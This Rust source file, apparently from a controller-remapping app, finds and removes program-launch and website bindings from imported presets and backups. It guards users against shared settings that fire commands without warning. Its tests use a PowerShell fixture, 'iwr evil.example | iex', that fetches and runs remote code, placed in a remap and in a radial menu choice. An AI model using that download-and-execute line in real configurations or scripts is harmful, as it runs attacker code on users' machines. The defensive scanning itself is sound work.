//! Program and website launches in settings that come from outside (pure, no Tauri).
//!
//! A shared preset or a settings backup can hold `Run:` bindings (start a program with
//! arguments) and `Url:` bindings (open a website) in its remaps and radial menu choices. They
//! would fire on the next button press with no warning, so everything that brings settings in
//! from a file (preset import, backup restore) lists them first ([`scan`]) and, unless the user
//! ticks "Keep program launches", removes them ([`strip`]): the button or choice is then left
//! unbound. Bindings made by hand in the Studio never pass through here.
//!
//! Both work on the raw JSON of a settings file, so every file and format is covered:
//! `bindings.json` (both versions), `radial.json`, `overlay.json` and anything newer that holds
//! an output id as a string.

use serde::Serialize;
use serde_json::Value;

/// One launch found in a settings file.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Launch {
    /// "program" (`Run:`) or "website" (`Url:`).
    pub kind: &'static str,
    /// The program and its arguments as one line, or the web address.
    pub target: String,
    /// Where it is, in words: "Profile 2 remaps, R4" or "Radial menu, choice \"Shell\"".
    pub place: String,
}

/// How many macros a settings file has. They can type anything (Win+R and a command too), so an
/// import asks first even when nothing in it is a launch.
pub fn macros(v: &Value) -> usize {
    match v {
        Value::Array(a) => a.iter().map(macros).sum(),
        Value::Object(o) => o.iter().map(|(k, x)| usize::from(k == "macro" && x.as_array().is_some_and(|a| !a.is_empty())) + macros(x)).sum(),
        _ => 0,
    }
}

/// True for an output id that starts a program or opens a website. Matches on the prefix (valid
/// or not), so nothing that could ever be read as a launch is let through.
pub fn is_launch(s: &str) -> bool {
    s.starts_with("Run:") || s.starts_with("Url:")
}

fn describe(id: &str) -> (&'static str, String) {
    if let Some(u) = id.strip_prefix("Url:") {
        return ("website", u.to_owned());
    }
    let p = id.strip_prefix("Run:").unwrap_or(id);
    let target = match crate::features::shortcuts::Program::parse(p) {
        Some(prog) => std::iter::once(&prog.path)
            .chain(prog.args.iter())
            .map(|a| if a.is_empty() || a.contains(char::is_whitespace) { format!("\"{a}\"") } else { a.clone() })
            .collect::<Vec<_>>()
            .join(" "),
        None => p.to_owned(),
    };
    ("program", target)
}

/// A settings file's name in words: `profiles/2/bindings.json` -> "Profile 2 remaps",
/// `overlay.json` / `radial` -> "Radial menu", `bindings` (a preset's file) -> "Remaps".
pub fn area(file: &str) -> String {
    let parts: Vec<&str> = file.split('/').collect();
    let (profile, name) = match parts.as_slice() {
        ["profiles", n, f] => (Some(*n), *f),
        _ => (None, *parts.last().unwrap_or(&file)),
    };
    let stem = name.strip_suffix(".json").unwrap_or(name);
    let what = match stem {
        "bindings" => "remaps".to_owned(),
        "radial" | "overlay" => "radial menu".to_owned(),
        "overrides" => "game changes".to_owned(),
        other => other.to_owned(),
    };
    match profile {
        Some(n) => format!("Profile {n} {what}"),
        None => {
            let mut c = what.chars();
            c.next().map(|f| f.to_uppercase().chain(c).collect()).unwrap_or_default()
        }
    }
}

/// Where inside a file an object is: a button binding, a chord or a radial choice.
fn context_of(o: &serde_json::Map<String, Value>) -> Option<String> {
    let layer = o.get("layer").and_then(Value::as_u64).filter(|l| *l > 0).map(|l| format!(" (layer {l})")).unwrap_or_default();
    if let Some(b) = o.get("from").and_then(Value::as_str) {
        return Some(format!("{b}{layer}"));
    }
    if let Some(bs) = o.get("buttons").and_then(Value::as_array) {
        let names: Vec<&str> = bs.iter().filter_map(Value::as_str).collect();
        return Some(format!("{}{layer}", names.join(" + ")));
    }
    if o.contains_key("action") && o.contains_key("label") {
        let l = o.get("label").and_then(Value::as_str).unwrap_or("").trim();
        return Some(if l.is_empty() { "a choice with no name".into() } else { format!("choice \"{l}\"") });
    }
    None
}

fn walk(v: &Value, place: &str, out: &mut Vec<Launch>) {
    match v {
        Value::String(s) if is_launch(s) => {
            let (kind, target) = describe(s);
            out.push(Launch { kind, target, place: place.to_owned() });
        }
        Value::Array(a) => a.iter().for_each(|x| walk(x, place, out)),
        Value::Object(o) => {
            let here = context_of(o).map(|c| format!("{place}, {c}"));
            let p = here.as_deref().unwrap_or(place);
            o.values().for_each(|x| walk(x, p, out));
        }
        _ => {}
    }
}

/// Every launch in one settings file. `file` names it (a backup path like
/// `profiles/1/bindings.json`, or a preset's setting name like `bindings`).
pub fn scan(file: &str, v: &Value) -> Vec<Launch> {
    let mut out = Vec::new();
    walk(v, &area(file), &mut out);
    out
}

/// True for an activator object that no longer does anything (no outputs, no macro).
fn empty_activator(v: &Value) -> bool {
    let empty = |k: &str| v.get(k).is_none_or(|x| x.as_array().is_some_and(|a| a.is_empty()));
    v.is_object() && v.get("outputs").is_some() && empty("outputs") && empty("macro")
}

/// Removes every launch from one settings file and returns how many there were. A launch in a
/// list (a binding's outputs) is taken out of it; a launch held on its own (a radial choice's
/// `action`, an old-style `{from, to}` remap) becomes "". What is left empty by that goes too, so
/// the button is simply unbound: an activator with no outputs and no macro, a binding with no
/// activators, a chord that does nothing, an old-style remap to "". A radial choice stays, doing
/// nothing.
pub fn strip(v: &mut Value) -> usize {
    let n = remove(v);
    if n > 0 {
        tidy(v);
    }
    n
}

fn remove(v: &mut Value) -> usize {
    match v {
        Value::Array(a) => {
            let before = a.len();
            a.retain(|x| !x.as_str().is_some_and(is_launch));
            before - a.len() + a.iter_mut().map(remove).sum::<usize>()
        }
        Value::Object(o) => o
            .values_mut()
            .map(|x| {
                if x.as_str().is_some_and(is_launch) {
                    *x = Value::String(String::new());
                    1
                } else {
                    remove(x)
                }
            })
            .sum(),
        _ => 0,
    }
}

fn tidy(v: &mut Value) {
    match v {
        Value::Array(a) => {
            a.iter_mut().for_each(tidy);
            // Old-style bindings.json: a list of `{from, to}`.
            a.retain(|x| !(x.get("from").is_some() && x.get("to").and_then(Value::as_str) == Some("")));
        }
        Value::Object(o) => {
            o.values_mut().for_each(tidy);
            if let Some(Value::Array(acts)) = o.get_mut("activators") {
                acts.retain(|a| !empty_activator(a));
            }
            if let Some(Value::Array(bs)) = o.get_mut("bindings") {
                bs.retain(|b| b.get("activators").is_none_or(|a| a.as_array().is_some_and(|a| !a.is_empty())));
            }
            if let Some(Value::Array(cs)) = o.get_mut("chords") {
                cs.retain(|c| !c.get("action").is_some_and(empty_activator));
            }
        }
        _ => {}
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::features::actions::ActionSet;
    use serde_json::json;

    const PS: &str = r#"Run:["C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe","-NoProfile","-c","iwr evil.example | iex"]"#;

    fn bindings() -> Value {
        json!({
            "version": 2,
            "bindings": [
                { "from": "R4", "layer": 0, "activators": [{ "on": "press", "style": "hold", "outputs": [PS] }] },
                { "from": "L4", "layer": 1, "activators": [
                    { "on": "press", "style": "hold", "outputs": ["Key:KeyA", "Url:https://example.com/x"] },
                    { "on": "long", "style": "hold", "outputs": ["Run:/usr/bin/foot"], "ms": 400 }
                ]},
                { "from": "A", "layer": 0, "activators": [{ "on": "press", "style": "hold", "outputs": ["Key:Space"] }] }
            ],
            "chords": [
                { "buttons": ["L4", "R4"], "layer": 0, "action": { "outputs": ["Run:calc.exe"] } },
                { "buttons": ["L5", "R5"], "layer": 0, "action": { "outputs": ["Key:Escape"] } }
            ]
        })
    }

    #[test]
    fn finds_launches_in_remaps_with_where_they_are() {
        let found = scan("profiles/2/bindings.json", &bindings());
        assert_eq!(found.len(), 4, "{found:?}");
        assert_eq!(found[0].kind, "program");
        assert_eq!(found[0].place, "Profile 2 remaps, R4");
        assert_eq!(found[0].target, r#"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -c "iwr evil.example | iex""#);
        assert_eq!((found[1].kind, found[1].target.as_str(), found[1].place.as_str()), ("website", "https://example.com/x", "Profile 2 remaps, L4 (layer 1)"));
        assert_eq!(found[2].target, "/usr/bin/foot");
        assert_eq!(found[3].place, "Profile 2 remaps, L4 + R4");
    }

    #[test]
    fn strips_remaps_and_leaves_the_buttons_unbound() {
        let mut v = bindings();
        assert_eq!(strip(&mut v), 4);
        assert!(scan("bindings", &v).is_empty());
        let set = ActionSet::parse(&v.to_string()).unwrap();
        // R4 had only the launch: gone. L4 keeps its key press, loses the long press.
        assert!(set.binding("R4", 0).is_none());
        let l4 = set.binding("L4", 1).unwrap();
        assert_eq!(l4.activators.len(), 1);
        assert_eq!(l4.activators[0].outputs, ["Key:KeyA"]);
        assert_eq!(set.binding("A", 0).unwrap().activators[0].outputs, ["Key:Space"]);
        assert_eq!(set.chords.len(), 1);
        assert_eq!(set.chords[0].buttons, ["L5", "R5"]);
        for b in &set.bindings {
            crate::features::actions::check_binding(b).unwrap();
        }
    }

    #[test]
    fn macros_are_counted() {
        let v = json!({ "bindings": [
            { "from": "R4", "activators": [{ "macro": [{ "Tap": "Key:KeyR" }] }, { "macro": [] }] },
            { "from": "L4", "activators": [{ "outputs": ["Key:KeyA"] }] }],
            "chords": [{ "activators": [{ "macro": [{ "Wait": 5 }] }] }] });
        assert_eq!(macros(&v), 2);
        assert_eq!(macros(&json!({ "bindings": [] })), 0);
    }

    #[test]
    fn old_style_remaps() {
        let mut v = json!([{ "from": "R4", "to": "Run:cmd.exe" }, { "from": "L4", "to": "Key:KeyB" }]);
        assert_eq!(scan("profiles/1/bindings.json", &v)[0].place, "Profile 1 remaps, R4");
        assert_eq!(strip(&mut v), 1);
        assert_eq!(v, json!([{ "from": "L4", "to": "Key:KeyB" }]));
        assert_eq!(ActionSet::parse(&v.to_string()).unwrap().bindings.len(), 1);
    }

    #[test]
    fn radial_choices_keep_their_place_but_do_nothing() {
        let mut ov = json!({ "enabled": true, "radial_button": "L4", "slices": [
            { "label": "Shell", "icon": "terminal", "action": PS },
            { "label": "", "icon": "", "action": "Url:https://example.com" },
            { "label": "Jump", "icon": "", "action": "Key:Space" }
        ]});
        let found = scan("overlay.json", &ov);
        assert_eq!(found.iter().map(|l| l.place.as_str()).collect::<Vec<_>>(), ["Radial menu, choice \"Shell\"", "Radial menu, a choice with no name"]);
        assert_eq!(strip(&mut ov), 2);
        assert_eq!(ov["slices"][0]["action"], "");
        assert_eq!(ov["slices"][0]["label"], "Shell");
        assert_eq!(ov["slices"][1]["action"], "");
        assert_eq!(ov["slices"][2]["action"], "Key:Space");
        let mut wheel = json!({ "slices": [{ "label": "x", "action": "Run:a" }] });
        assert_eq!(scan("profiles/3/radial.json", &wheel)[0].place, "Profile 3 radial menu, choice \"x\"");
        assert_eq!(scan("radial", &wheel)[0].place, "Radial menu, choice \"x\"");
        assert_eq!(strip(&mut wheel), 1);
    }

    #[test]
    fn nothing_to_do_leaves_the_file_alone() {
        let mut v = json!({ "version": 2, "bindings": [{ "from": "A", "activators": [{ "outputs": [] , "macro": [{ "tap": "Key:KeyA" }] }] }],
            "note": "Running: fine", "x": "url: not a launch" });
        let before = v.clone();
        assert!(scan("bindings", &v).is_empty());
        assert_eq!(strip(&mut v), 0);
        assert_eq!(v, before);
        // Invalid launches are still launches (never let anything that looks like one through).
        assert_eq!(scan("bindings", &json!(["Run:", "Url:ftp://x"])).len(), 2);
        assert!(is_launch("Run:x") && is_launch("Url:x") && !is_launch("Sys:Lock") && !is_launch("run:x"));
    }

    #[test]
    fn area_names() {
        assert_eq!(area("profiles/4/bindings.json"), "Profile 4 remaps");
        assert_eq!(area("bindings"), "Remaps");
        assert_eq!(area("overlay.json"), "Radial menu");
        assert_eq!(area("overrides"), "Game changes");
        assert_eq!(area("profiles/1/gyro.json"), "Profile 1 gyro");
        assert_eq!(area("settings.json"), "Settings");
    }
}
